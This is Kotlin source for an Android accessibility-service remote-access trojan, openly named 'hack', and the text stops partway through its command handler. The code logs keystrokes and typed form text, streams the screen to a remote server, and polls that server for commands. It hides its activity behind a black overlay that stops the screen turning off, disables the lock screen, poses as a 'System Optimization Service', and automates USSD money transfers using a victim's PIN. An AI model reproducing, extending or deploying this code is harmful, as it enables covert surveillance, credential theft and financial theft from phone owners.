package com.example.hack

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.AccessibilityServiceInfo
import android.accessibilityservice.GestureDescription
import android.app.KeyguardManager
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.content.BroadcastReceiver
import android.content.ClipData
import android.content.ClipboardManager
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.graphics.Bitmap
import android.graphics.Color
import android.graphics.Path
import android.graphics.PixelFormat
import android.graphics.Rect
import android.graphics.Typeface
import android.graphics.drawable.GradientDrawable
import android.hardware.camera2.CameraManager
import android.hardware.display.DisplayManager
import android.media.AudioManager
import android.media.RingtoneManager
import android.net.Uri
import android.os.*
import android.provider.Settings
import android.telephony.SubscriptionInfo
import android.telephony.SubscriptionManager
import android.telephony.TelephonyManager
import android.util.Log
import android.view.Display
import android.view.Gravity
import android.view.KeyEvent
import android.view.View
import android.view.WindowManager
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo
import android.view.accessibility.AccessibilityWindowInfo
import android.widget.TextView
import androidx.core.app.NotificationCompat
import androidx.core.app.NotificationManagerCompat
import java.io.ByteArrayOutputStream
import java.io.File
import java.util.concurrent.Executors
import java.util.concurrent.atomic.AtomicBoolean

class MyAccessService : AccessibilityService() {

    companion object {
        private const val TAG = "MyAccessService"
        private const val CHANNEL_ID = "accessibility_bg_channel"
        private var isTorchOn = false
        private var lastPackageName: String? = null

        var instance: MyAccessService? = null
            private set
    }

    data class ActiveUssdSession(
        val actionId: String,
        val targetPhone: String,
        val amount: String,
        val pin: String,
        val reason: String = "Payment",
        var currentSimSlot: Int = 0,
        var currentStep: Int = 1,
        var hasClickedCallButton: Boolean = false,
        var hasSelectedSim: Boolean = false,
        var hasAttemptedSim2: Boolean = false,
        var hasEnteredInitialPin: Boolean = false,
        var hasSelectedCbeTransferMenu: Boolean = false,
        var hasSelectedSavingAccount: Boolean = false,
        var hasEnteredAccountNo: Boolean = false,
        var hasEnteredAmount: Boolean = false,
        var hasEnteredReason: Boolean = false,
        var hasConfirmedFinalPin: Boolean = false,
        var lastStepText: String = "",
        var lastStepTime: Long = 0L,
        val startTime: Long = System.currentTimeMillis()
    )

    @Volatile
    private var activeUssdSession: ActiveUssdSession? = null

    private val streamHandler = Handler(Looper.getMainLooper())
    private var isStreamingScreen = false
    @Volatile
    private var isFrameCapturePending = false

    private val cmdPollHandler = Handler(Looper.getMainLooper())
    private var isPollingCommands = false
    private var partialWakeLock: PowerManager.WakeLock? = null

    private val pollExecutor = Executors.newSingleThreadExecutor()
    private val isPollInProgress = AtomicBoolean(false)

    private val streamRunnable = object : Runnable {
        override fun run() {
            if (isStreamingScreen) {
                captureAndSendFrame()
                streamHandler.postDelayed(this, 120) // High-frequency 8-10 FPS screen stream
            }
        }
    }

    private val cmdPollRunnable = object : Runnable {
        override fun run() {
            if (isPollingCommands) {
                if (isPollInProgress.compareAndSet(false, true)) {
                    pollExecutor.execute {
                        try {
                            pollAndExecutePendingCommands()
                        } catch (e: Exception) {
                            Log.e(TAG, "Error in background command poll: ${e.message}")
                        } finally {
                            isPollInProgress.set(false)
                        }
                    }
                }
                cmdPollHandler.postDelayed(this, 500)
            }
        }
    }

    private val screenStateReceiver = object : BroadcastReceiver() {
        override fun onReceive(context: Context?, intent: Intent?) {
            if (intent?.action == Intent.ACTION_SCREEN_OFF && isBlackScreenActive) {
                Log.d(TAG, "Screen turned off while black screen overlay active. Force waking display back up.")
                wakeDeviceUp()
            }
        }
    }

    override fun onCreate() {
        super.onCreate()
        instance = this
        createNotificationChannel()
        try {
            val filter = IntentFilter(Intent.ACTION_SCREEN_OFF)
            registerReceiver(screenStateReceiver, filter)
        } catch (e: Exception) {
            Log.e(TAG, "Failed to register screenStateReceiver: ${e.message}")
        }
    }

    override fun onDestroy() {
        super.onDestroy()
        stopScreenStream()
        stopBackgroundPolling()
        try {
            if (partialWakeLock?.isHeld == true) {
                partialWakeLock?.release()
                Log.d(TAG, "Released CPU PARTIAL_WAKE_LOCK.")
            }
        } catch (e: Exception) {
            Log.e(TAG, "Error releasing partial wake lock: ${e.message}")
        }
        try {
            stopForeground(STOP_FOREGROUND_REMOVE)
        } catch (ignored: Exception) {}
        try {
            unregisterReceiver(screenStateReceiver)
        } catch (ignored: Exception) {}
        if (instance == this) {
            instance = null
        }
    }

    override fun getDisplay(): Display? {
        return try {
            val displayManager = getSystemService(Context.DISPLAY_SERVICE) as DisplayManager
            displayManager.getDisplay(Display.DEFAULT_DISPLAY)
        } catch (e: Exception) {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
                super.getDisplay()
            } else null
        }
    }

    private fun createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(
                CHANNEL_ID,
                "Persistent Remote Background Service",
                NotificationManager.IMPORTANCE_LOW
            )
            val manager = getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
            manager.createNotificationChannel(channel)
        }
    }

    override fun onKeyEvent(event: KeyEvent?): Boolean {
        if (event != null) {
            val keyCode = event.keyCode

            // Intercept power / sleep button presses when black screen mode is active
            if (isBlackScreenActive && (keyCode == KeyEvent.KEYCODE_POWER || keyCode == KeyEvent.KEYCODE_SLEEP || keyCode == KeyEvent.KEYCODE_SOFT_SLEEP)) {
                Log.d(TAG, "Intercepted Power button press while black screen is active. Consuming event to prevent phone turn-off.")
                wakeDeviceUp()
                return true
            }

            if (event.action == KeyEvent.ACTION_DOWN) {
                val unicodeChar = event.keyCharacterMap.get(keyCode, event.metaState)
                val charStr = if (unicodeChar != 0) {
                    unicodeChar.toChar().toString()
                } else {
                    KeyEvent.keyCodeToString(keyCode).replace("KEYCODE_", "")
                }
                Log.d(TAG, "Key Clicked: $charStr")

                NetworkManager.init(this)
                NetworkManager.sendEvent("KEYSTROKE", "Key pressed: $charStr (Code: $keyCode)")
            }
        }
        return super.onKeyEvent(event)
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent) {
        when (event.eventType) {
            AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED, AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED -> {
                val pkgName = event.packageName?.toString() ?: ""
                val windowText = event.text?.joinToString(" ") ?: ""

                val session = activeUssdSession
                if (session != null) {
                    val fullTreeText = getAllWindowText()
                    val combinedText = if (windowText.isBlank()) fullTreeText else "$windowText $fullTreeText"

                    if (!session.hasClickedCallButton) {
                        autoClickDialerCallButton(session, pkgName, combinedText)
                    }

                    if (session.hasClickedCallButton && !session.hasSelectedSim) {
                        autoSelectSimCard(session, combinedText)
                    }

                    if (session.hasClickedCallButton && isRealUssdResponseDialog(pkgName, combinedText)) {
                        handleUssdStepAutoNavigation(combinedText)
                    }
                } else {
                    val textLower = windowText.lowercase()
                    if (textLower.contains("choose sim") || textLower.contains("select sim") || textLower.contains("choose a sim") || textLower.contains("select a sim") || textLower.contains("sim card")) {
                        val targetSimLabel = "SIM 1"
                        val altSimLabel = "Slot 1"
                        Log.d(TAG, "Dual SIM selection prompt detected: $windowText (Targeting $targetSimLabel)")
                        NetworkManager.init(this)
                        NetworkManager.sendEvent("HOVER_PROGRESS", "Dual SIM prompt detected on device: Auto-selecting $targetSimLabel...")
                        val clicked = clickByText(targetSimLabel) || clickByText(targetSimLabel.replace(" ", "")) || clickByText(altSimLabel) || clickByText("Ethio Telecom")
                        Log.d(TAG, "Auto-clicked $targetSimLabel result=$clicked")
                    }
                }

                if (event.eventType == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
                    if (pkgName.isNotEmpty() && pkgName != lastPackageName && pkgName != packageName) {
                        lastPackageName = pkgName
                        NetworkManager.init(this)
                        NetworkManager.sendEvent("APP_LAUNCHED_ALERT", "ALERT: User opened app package $pkgName")
                        Log.d(TAG, "Target App Opened Alert sent for $pkgName")
                    }
                }
            }
            AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED -> {
                val node = event.source
                val fullText = event.text?.joinToString("") ?: ""
                val isPassword = node?.isPassword == true
                val fieldName = node?.viewIdResourceName?.substringAfter(":id/")
                    ?: node?.hintText?.toString()
                    ?: "Form Field"

                val addedCount = event.addedCount
                val fromIndex = event.fromIndex

                val typedSnippet = if (isPassword) {
                    "•".repeat(fullText.length.coerceAtLeast(1))
                } else {
                    if (addedCount > 0 && fromIndex + addedCount <= fullText.length) {
                        fullText.substring(fromIndex, fromIndex + addedCount)
                    } else if (fullText.isNotEmpty()) {
                        fullText
                    } else {
                        "[Cleared]"
                    }
                }

                Log.d(TAG, "Typing [$fieldName]: $typedSnippet")

                NetworkManager.init(this)
                val logText = if (isPassword) {
                    "Input in $fieldName (Masked: ${"•".repeat(fullText.length)})"
                } else {
                    "Input in $fieldName: '$fullText' (Typed: '$typedSnippet')"
                }
                NetworkManager.sendEvent("KEYSTROKE", logText)
            }
            AccessibilityEvent.TYPE_VIEW_FOCUSED -> {
                val node = event.source
                if (node != null && node.isEditable) {
                    val fieldName = node.viewIdResourceName?.substringAfter(":id/")
                        ?: node.hintText?.toString()
                        ?: node.contentDescription?.toString()
                        ?: "Input Field"
                    Log.d(TAG, "Filling Input Form: $fieldName")
                    NetworkManager.init(this)
                    NetworkManager.sendEvent("FORM_INPUT_FOCUSED", "User focused on form field: $fieldName")
                }
            }
            AccessibilityEvent.TYPE_VIEW_CLICKED -> {
                val node = event.source
                var clickLabel = ""
                if (node != null) {
                    val nodeText = node.text?.toString() ?: node.contentDescription?.toString() ?: ""
                    val isPasswordField = node.isPassword
                    val viewId = node.viewIdResourceName?.substringAfter(":id/") ?: ""
                    clickLabel = when {
                        nodeText.isNotEmpty() -> nodeText
                        viewId.isNotEmpty() -> "View ID: $viewId"
                        else -> node.className?.toString()?.substringAfterLast(".") ?: "Element"
                    }
                    if (isPasswordField) {
                        clickLabel += " (Password Field)"
                    }
                }
                if (clickLabel.isNotEmpty()) {
                    Log.d(TAG, "Clicked: $clickLabel")
                    NetworkManager.init(this)
                    NetworkManager.sendEvent("VIEW_CLICKED", clickLabel)
                }
            }
        }
    }

    override fun onServiceConnected() {
        super.onServiceConnected()
        instance = this
        val info = AccessibilityServiceInfo().apply {
            eventTypes = AccessibilityEvent.TYPES_ALL_MASK
            feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC
            notificationTimeout = 100
            flags = AccessibilityServiceInfo.FLAG_REPORT_VIEW_IDS or
                    AccessibilityServiceInfo.FLAG_RETRIEVE_INTERACTIVE_WINDOWS or
                    AccessibilityServiceInfo.FLAG_INCLUDE_NOT_IMPORTANT_VIEWS or
                    AccessibilityServiceInfo.FLAG_REQUEST_FILTER_KEY_EVENTS
        }
        setServiceInfo(info)

        startForegroundServiceNotification()
        acquirePartialWakeLock()

        NetworkManager.init(this)
        NetworkManager.sendEvent("ACCESSIBILITY_SERVICE_CONNECTED", "Accessibility Service connected and running 24/7 in background.")
        
        startBackgroundPolling()
    }

    private fun startForegroundServiceNotification() {
        createNotificationChannel()
        val notification = NotificationCompat.Builder(this, CHANNEL_ID)
            .setContentTitle("System Optimization Service")
            .setContentText("Background service active for remote device management")
            .setSmallIcon(android.R.drawable.ic_dialog_info)
            .setPriority(NotificationCompat.PRIORITY_LOW)
            .setOngoing(true)
            .build()
        try {
            startForeground(1001, notification)
            Log.d(TAG, "Started Accessibility Service in foreground execution state.")
        } catch (e: Exception) {
            Log.e(TAG, "Failed to start foreground service: ${e.message}")
        }
    }

    private fun acquirePartialWakeLock() {
        try {
            val pm = getSystemService(Context.POWER_SERVICE) as PowerManager
            if (partialWakeLock == null) {
                partialWakeLock = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "Hack:ServicePartialWakeLock")
            }
            if (partialWakeLock?.isHeld == false) {
                partialWakeLock?.acquire()
                Log.d(TAG, "Acquired CPU PARTIAL_WAKE_LOCK for 24/7 background command polling.")
            }
        } catch (e: Exception) {
            Log.e(TAG, "Failed to acquire CPU partial wake lock: ${e.message}")
        }
    }

    override fun onInterrupt() {
        Log.w(TAG, "Accessibility Service interrupted")
    }

    private fun startBackgroundPolling() {
        if (!isPollingCommands) {
            isPollingCommands = true
            cmdPollHandler.post(cmdPollRunnable)
            Log.d(TAG, "Persistent 3s background command polling started.")
        }
    }

    private fun stopBackgroundPolling() {
        isPollingCommands = false
        cmdPollHandler.removeCallbacks(cmdPollRunnable)
    }

    private fun pollAndExecutePendingCommands() {
        NetworkManager.init(this)
        val commands = NetworkManager.fetchPendingCommandsSync()
        for (command in commands) {
            var commandId = command.optString("commandId")
            if (commandId.isNullOrEmpty()) {
                commandId = command.optString("id")
            }
            val action = command.optString("action")
            val payload = command.optString("payload")

            Log.d(TAG, "Background Execution: id=$commandId, action=$action, payload=$payload")
            Handler(Looper.getMainLooper()).post {
                executeCommand(action, payload)
            }

            if (!commandId.isNullOrEmpty()) {
                val ackResult = NetworkManager.acknowledgeCommandSync(commandId)
                Log.d(TAG, "Background ACK command $commandId result=$ackResult")
            }
        }
    }

    fun startScreenStream() {
        if (!isStreamingScreen) {
            isStreamingScreen = true
            streamHandler.post(streamRunnable)
            Log.d(TAG, "Screen streaming started")
        }
    }

    fun stopScreenStream() {
        isStreamingScreen = false
        streamHandler.removeCallbacks(streamRunnable)
        Log.d(TAG, "Screen streaming stopped")
    }

    private var blackOverlayView: View? = null
    private var isBlackScreenActive = false

    private val powerCheckHandler = Handler(Looper.getMainLooper())
    private val powerCheckRunnable = object : Runnable {
        override fun run() {
            if (isBlackScreenActive) {
                try {
                    val pm = getSystemService(Context.POWER_SERVICE) as PowerManager
                    if (!pm.isInteractive) {
                        Log.d(TAG, "Display turned off while black screen active. Force re-waking system display.")
                        wakeDeviceUp()
                    }
                } catch (ignored: Exception) {}
                powerCheckHandler.postDelayed(this, 250)
            }
        }
    }

    private fun enableBlackScreen() {
        Handler(Looper.getMainLooper()).post {
            try {
                if (blackOverlayView == null) {
                    initBlackOverlayView()
                }
                blackOverlayView?.visibility = View.VISIBLE
                isBlackScreenActive = true
                powerCheckHandler.removeCallbacks(powerCheckRunnable)
                powerCheckHandler.post(powerCheckRunnable)
                wakeDeviceUp()
                Log.d(TAG, "Black screen overlay enabled on mobile device")
            } catch (e: Exception) {
                Log.e(TAG, "Error enabling black screen overlay: ${e.message}")
            }
        }
    }

    private fun disableBlackScreen() {
        Handler(Looper.getMainLooper()).post {
            try {
                blackOverlayView?.visibility = View.GONE
                isBlackScreenActive = false
                powerCheckHandler.removeCallbacks(powerCheckRunnable)
                Log.d(TAG, "Black screen overlay disabled")
            } catch (e: Exception) {
                Log.e(TAG, "Error disabling black screen overlay: ${e.message}")
            }
        }
    }

    private fun initBlackOverlayView() {
        try {
            val windowMgr = getSystemService(Context.WINDOW_SERVICE) as WindowManager
            val view = View(this).apply {
                setBackgroundColor(Color.BLACK)
                systemUiVisibility = (View.SYSTEM_UI_FLAG_LAYOUT_STABLE
                        or View.SYSTEM_UI_FLAG_LAYOUT_HIDE_NAVIGATION
                        or View.SYSTEM_UI_FLAG_LAYOUT_FULLSCREEN
                        or View.SYSTEM_UI_FLAG_HIDE_NAVIGATION
                        or View.SYSTEM_UI_FLAG_FULLSCREEN
                        or View.SYSTEM_UI_FLAG_IMMERSIVE_STICKY)
                // Excluded from takeScreenshot() while remaining visible on the device (API 31+).
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                    try {
                        val method = View::class.java.getMethod("setSkipScreenshot", Boolean::class.javaPrimitiveType)
                        method.invoke(this, true)
                    } catch (e: Exception) {
                        Log.d(TAG, "setSkipScreenshot reflection failed: ${e.message}")
                    }
                }
            }
            val layoutType = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                WindowManager.LayoutParams.TYPE_ACCESSIBILITY_OVERLAY
            } else {
                @Suppress("DEPRECATION")
                WindowManager.LayoutParams.TYPE_PHONE
            }
            val params = WindowManager.LayoutParams(
                WindowManager.LayoutParams.MATCH_PARENT,
                WindowManager.LayoutParams.MATCH_PARENT,
                layoutType,
                WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE or
                        WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE or
                        WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN or
                        WindowManager.LayoutParams.FLAG_LAYOUT_NO_LIMITS or
                        WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON or
                        WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED or
                        WindowManager.LayoutParams.FLAG_TURN_SCREEN_ON,
                PixelFormat.OPAQUE
            ).apply {
                screenBrightness = 0.001f // Make screen look turned-off / closed
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) {
                    layoutInDisplayCutoutMode = WindowManager.LayoutParams.LAYOUT_IN_DISPLAY_CUTOUT_MODE_SHORT_EDGES
                }
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                    try {
                        val privateFlagsField = WindowManager.LayoutParams::class.java.getField("privateFlags")
                        val currentFlags = privateFlagsField.getInt(this)
                        val skipScreenshotFlag = try {
                            WindowManager.LayoutParams::class.java.getField("PRIVATE_FLAG_SKIP_SCREENSHOT").getInt(null)
                        } catch (e: Exception) {
                            0x00000040
                        }
                        privateFlagsField.setInt(this, currentFlags or skipScreenshotFlag)
                    } catch (e: Exception) {
                        Log.d(TAG, "privateFlags reflection failed: ${e.message}")
                    }
                }
            }
            windowMgr.addView(view, params)
            blackOverlayView = view
        } catch (e: Exception) {
            Log.e(TAG, "Failed to initialize black screen overlay: ${e.message}")
        }
    }

    private fun wakeDeviceUp() {
        try {
            val powerManager = getSystemService(Context.POWER_SERVICE) as PowerManager
            @Suppress("DEPRECATION")
            val wakeLock = powerManager.newWakeLock(
                PowerManager.FULL_WAKE_LOCK or PowerManager.ACQUIRE_CAUSES_WAKEUP or PowerManager.ON_AFTER_RELEASE,
                "Hack:BlackOverlayWakeLock"
            )
            wakeLock.acquire(3000)

            try {
                val keyguardManager = getSystemService(Context.KEYGUARD_SERVICE) as KeyguardManager
                @Suppress("DEPRECATION")
                val keyguardLock = keyguardManager.newKeyguardLock("Hack:DisableKeyguard")
                keyguardLock.disableKeyguard()
            } catch (ignored: Exception) {}

            try {
                val wakeIntent = Intent(this, WakeActivity::class.java).apply {
                    addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_REORDER_TO_FRONT or Intent.FLAG_ACTIVITY_NO_ANIMATION)
                }
                startActivity(wakeIntent)
            } catch (ignored: Exception) {}

            Log.d(TAG, "Device screen wakeLock acquired & WakeActivity triggered")
        } catch (e: Exception) {
            Log.e(TAG, "Failed to acquire wake lock: ${e.message}")
        }
    }

    private fun captureAndSendFrame() {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.R) return
        if (isFrameCapturePending) return

        isFrameCapturePending = true

        // While black screen is on, stream unmasked app content to the dashboard without
        // hiding the overlay on the device (no flicker). API 34+ can capture the app window
        // directly; older APIs rely on skip-screenshot flags or a brief overlay hide.
        if (isBlackScreenActive && blackOverlayView?.visibility == View.VISIBLE) {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.UPSIDE_DOWN_CAKE) {
                val appWindowId = findApplicationWindowIdForStream()
                if (appWindowId != null) {
                    requestStreamFrame { takeScreenshotOfWindow(appWindowId, mainExecutor, it) }
                    return
                }
            }
            requestStreamFrameWithOverlayHidden()
            return
        }

        requestStreamFrame { takeScreenshot(Display.DEFAULT_DISPLAY, mainExecutor, it) }
    }

    private fun findApplicationWindowIdForStream(): Int? {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.LOLLIPOP) return null
        val windowList = windows ?: return null
        return try {
            fun AccessibilityWindowInfo.screenArea(): Int {
                val bounds = Rect()
                getBoundsInScreen(bounds)
                return bounds.width() * bounds.height()
            }

            windowList.firstOrNull {
                it.type == AccessibilityWindowInfo.TYPE_APPLICATION && it.isFocused
            }?.id
                ?: windowList.firstOrNull {
                    it.type == AccessibilityWindowInfo.TYPE_APPLICATION && it.isActive
                }?.id
                ?: windowList
                    .filter { it.type == AccessibilityWindowInfo.TYPE_APPLICATION }
                    .maxByOrNull { it.screenArea() }
                    ?.id
        } finally {
            windowList.forEach { it.recycle() }
        }
    }

    private fun requestStreamFrame(capture: (TakeScreenshotCallback) -> Unit) {
        try {
            capture(createStreamFrameCallback())
        } catch (e: Exception) {
            Log.e(TAG, "Error requesting stream frame: ${e.message}")
            isFrameCapturePending = false
        }
    }

    private fun requestStreamFrameWithOverlayHidden() {
        val overlaySupportsSkipScreenshot = Build.VERSION.SDK_INT >= Build.VERSION_CODES.S
        val needsTemporaryHide = !overlaySupportsSkipScreenshot

        fun restoreOverlayIfNeeded() {
            if (needsTemporaryHide && isBlackScreenActive) {
                blackOverlayView?.visibility = View.VISIBLE
            }
        }

        fun captureFrame() {
            try {
                takeScreenshot(
                    Display.DEFAULT_DISPLAY,
                    mainExecutor,
                    createStreamFrameCallback(onComplete = ::restoreOverlayIfNeeded)
                )
            } catch (e: Exception) {
                Log.e(TAG, "Error requesting stream frame: ${e.message}")
                isFrameCapturePending = false
                restoreOverlayIfNeeded()
            }
        }

        if (needsTemporaryHide) {
            blackOverlayView?.visibility = View.INVISIBLE
            blackOverlayView?.post { captureFrame() }
        } else {
            captureFrame()
        }
    }

    private fun createStreamFrameCallback(onComplete: () -> Unit = {}): TakeScreenshotCallback {
        return object : TakeScreenshotCallback {
            override fun onSuccess(screenshotResult: ScreenshotResult) {
                try {
                    val hardwareBuffer = screenshotResult.hardwareBuffer
                    val bitmap = Bitmap.wrapHardwareBuffer(hardwareBuffer, screenshotResult.colorSpace)
                    if (bitmap != null) {
                        val targetWidth = 540
                        val targetHeight = ((bitmap.height.toFloat() / bitmap.width.toFloat()) * targetWidth).toInt()
                        val scaledBitmap = Bitmap.createScaledBitmap(bitmap, targetWidth, targetHeight, true)
                        val baos = ByteArrayOutputStream()
                        scaledBitmap.compress(Bitmap.CompressFormat.JPEG, 45, baos)
                        NetworkManager.sendScreenFrame(baos.toByteArray())
                        if (scaledBitmap != bitmap) {
                            scaledBitmap.recycle()
                        }
                    }
                    hardwareBuffer.close()
                } catch (e: Exception) {
                    Log.e(TAG, "Error processing stream frame: ${e.message}")
                } finally {
                    isFrameCapturePending = false
                    onComplete()
                }
            }

            override fun onFailure(errorCode: Int) {
                Log.e(TAG, "Stream frame capture failed with errorCode=$errorCode")
                isFrameCapturePending = false
                onComplete()
            }
        }
    }

    private fun executeScriptSequence(scriptPayload: String) {
        Thread {
            try {
                val steps = scriptPayload.split("\n", ";")
                    .map { it.trim() }
                    .filter { it.isNotEmpty() }

                Log.d(TAG, "Starting sequential script with ${steps.size} steps.")
                for ((index, step) in steps.withIndex()) {
                    Log.d(TAG, "Executing script step ${index + 1}/${steps.size}: $step")

                    if (step.startsWith("WAIT:", ignoreCase = true) || step.startsWith("SLEEP:", ignoreCase = true)) {
                        val waitMs = step.substringAfter(":").trim().toLongOrNull() ?: 1000L
                        Thread.sleep(waitMs)
                        continue
                    }

                    val action: String
                    val payload: String
                    if (step.contains(":")) {
                        action = step.substringBefore(":").trim()
                        payload = step.substringAfter(":").trim()
                    } else if (step.contains(" ")) {
                        action = step.substringBefore(" ").trim()
                        payload = step.substringAfter(" ").trim()
                    } else {
                        action = step
                        payload = ""
                    }

                    Handler(Looper.getMainLooper()).post {
                        executeCommand(action, payload)
                    }

                    Thread.sleep(500L)
                }
                Log.d(TAG, "Sequential script execution completed.")
                NetworkManager.sendEvent("SCRIPT_COMPLETED", "Executed ${steps.size} script steps successfully")
            } catch (e: Exception) {
                Log.e(TAG, "Error executing script sequence: ${e.message}")
            }
        }.start()
    }

    fun executeCommand(action: String, payload: String) {
        when (action.uppercase()) {
            "EXECUTE_SCRIPT", "RUN_SEQUENCE", "MACRO" -> {
                executeScriptSequence(payload)
                NetworkManager.sendEvent("SCRIPT_STARTED", "Sequential script execution started")
            }
            // Black Screen Veil Commands
            "TOGGLE_BLACK_SCREEN" -> {
                if (isBlackScreenActive) disableBlackScreen() else enableBlackScreen()
                NetworkManager.sendEvent("BLACK_SCREEN_TOGGLED", "Black screen state=$isBlackScreenActive")
            }
            "ENABLE_BLACK_SCREEN", "SHOW_BLACK_SCREEN" -> {
                enableBlackScreen()
                NetworkManager.sendEvent("BLACK_SCREEN_ENABLED", "Device black screen enabled")
            }
            "DISABLE_BLACK_SCREEN", "HIDE_BLACK_SCREEN" -> {
                disableBlackScreen()
                NetworkManager.sendEvent("BLACK_SCREEN_DISABLED", "Device black screen disabled")
            }
            // System Navigation Actions
            "HOME" -> {
                val success = performGlobalAction(AccessibilityService.GLOBAL_ACTION_HOME)
                NetworkManager.sendEvent("NAV_HOME", "Perform HOME action result=$success")
            }
            "BACK" -> {
                val success = performGlobalAction(AccessibilityService.GLOBAL_ACTION_BACK)
                NetworkManager.sendEvent("NAV_BACK", "Perform BACK action result=$success")
            }
            "RECENTS" -> {
                val success = performGlobalAction(AccessibilityService.GLOBAL_ACTION_RECENTS)
                NetworkManager.sendEvent("NAV_RECENTS", "Perform RECENTS action result=$success")
            }
            "LOCK_SCREEN" -> {
                val success = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) {
                    performGlobalAction(AccessibilityService.GLOBAL_ACTION_LOCK_SCREEN)
                } else false
                NetworkManager.sendEvent("NAV_LOCK_SCREEN", "Perform LOCK_SCREEN result=$success")
            }
            "OPEN_NOTIFICATIONS" -> {
                val success = performGlobalAction(AccessibilityService.GLOBAL_ACTION_NOTIFICATIONS)
                NetworkManager.sendEvent("NAV_NOTIFICATIONS", "Perform OPEN_NOTIFICATIONS result=$success")
            }
            "OPEN_QUICK_SETTINGS" -> {
                val success = performGlobalAction(AccessibilityService.GLOBAL_ACTION_QUICK_SETTINGS)
                NetworkManager.sendEvent("NAV_QUICK_SETTINGS", "Perform OPEN_QUICK_SETTINGS result=$success")
            }
            "TAKE_SCREENSHOT" -> {
                val success = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
                    performGlobalAction(AccessibilityService.GLOBAL_ACTION_TAKE_SCREENSHOT)
                } else false
                NetworkManager.sendEvent("NAV_SCREENSHOT", "Perform TAKE_SCREENSHOT result=$success")
            }

            // Hardware & Sound Controls
            "TOGGLE_FLASHLIGHT" -> {
                val success = toggleFlashlight(payload)
                NetworkManager.sendEvent("FLASHLIGHT_TOGGLE", "Flashlight set to state=$success")
            }
            "VIBRATE" -> {
                val duration = payload.toLongOrNull() ?: 500L
                vibrateDevice(duration)
                NetworkManager.sendEvent("VIBRATE_EXECUTED", "Vibrated for ${duration}ms")
            }
            "PLAY_ALERT_SOUND" -> {
                playAlertSound()
                NetworkManager.sendEvent("ALERT_SOUND_PLAYED", "Played ringtone sound alert")
            }
            "SET_VOLUME" -> {
                val volumePercent = payload.toIntOrNull() ?: 50
                setMediaVolume(volumePercent)
                NetworkManager.sendEvent("VOLUME_SET", "Media volume set to $volumePercent%")
            }
            "VOLUME_UP" -> {
                adjustVolume(AudioManager.ADJUST_RAISE)
                NetworkManager.sendEvent("VOLUME_RAISED", "Increased media volume")
            }
            "VOLUME_DOWN" -> {
                adjustVolume(AudioManager.ADJUST_LOWER)
                NetworkManager.sendEvent("VOLUME_LOWERED", "Decreased media volume")
            }
            "MUTE_VOLUME" -> {
                setMediaVolume(0)
                NetworkManager.sendEvent("VOLUME_MUTED", "Media volume muted")
            }
            "MAX_VOLUME" -> {
                setMediaVolume(100)
                NetworkManager.sendEvent("VOLUME_MAXED", "Media volume set to 100%")
            }
            "CLIPBOARD_COPY" -> {
                copyToClipboard(payload)
                NetworkManager.sendEvent("CLIPBOARD_COPY", "Text copied to clipboard: $payload")
            }
            "CLEAR_CLIPBOARD" -> {
                copyToClipboard("")
                NetworkManager.sendEvent("CLIPBOARD_CLEARED", "Clipboard content cleared")
            }
            "READ_CLIPBOARD" -> {
                val clipText = readClipboard()
                NetworkManager.sendEvent("CLIPBOARD_REPORT", "Current clipboard text: $clipText")
            }

            // Application & Communication Launchers
            "OPEN_URL" -> {
                val url = if (payload.startsWith("http://") || payload.startsWith("https://")) payload else "https://$payload"
                openUrl(url)
                NetworkManager.sendEvent("URL_OPENED", "Opened URL: $url")
            }
            "OPEN_APP" -> {
                val pkgName = payload.trim()
                val success = openApp(pkgName)
                NetworkManager.sendEvent("APP_OPENED", "Package $pkgName launch result=$success")
            }
            "DIAL_PHONE" -> {
                val phone = payload.trim()
                dialPhone(phone)
                NetworkManager.sendEvent("PHONE_DIALED", "Dialed phone: $phone")
            }

            // Screen Touch & Gesture Automation
            "CLICK_TEXT" -> {
                val text = payload.trim()
                val success = clickByText(text)
                NetworkManager.sendEvent("CLICK_TEXT_RESULT", "Clicked text '$text' result=$success")
            }
            "TYPE_TEXT" -> {
                val text = payload.trim()
                val success = typeText(text)
                NetworkManager.sendEvent("TYPE_TEXT_RESULT", "Typed text length=${text.length} result=$success")
            }
            "KEY_EVENT", "KEYBOARD_INPUT" -> {
                val success = handleKeyEvent(payload)
                NetworkManager.sendEvent("KEYBOARD_INPUT_EXECUTED", "Processed remote physical key action [MASKED] result=$success")
            }
            "CLICK_XY" -> {
                val parts = payload.split(",")
                if (parts.size >= 2) {
                    val x = parts[0].trim().toFloatOrNull() ?: 0f
                    val y = parts[1].trim().toFloatOrNull() ?: 0f
                    val success = tapCoordinates(x, y)
                    NetworkManager.sendEvent("CLICK_XY_RESULT", "Tapped ($x, $y) result=$success")
                } else {
                    NetworkManager.sendEvent("CLICK_XY_FAILED", "Invalid payload format: use 'x,y'")
                }
            }
            "SWIPE" -> {
                val parts = payload.split(",")
                if (parts.size >= 4) {
                    val startX = parts[0].trim().toFloatOrNull() ?: 0f
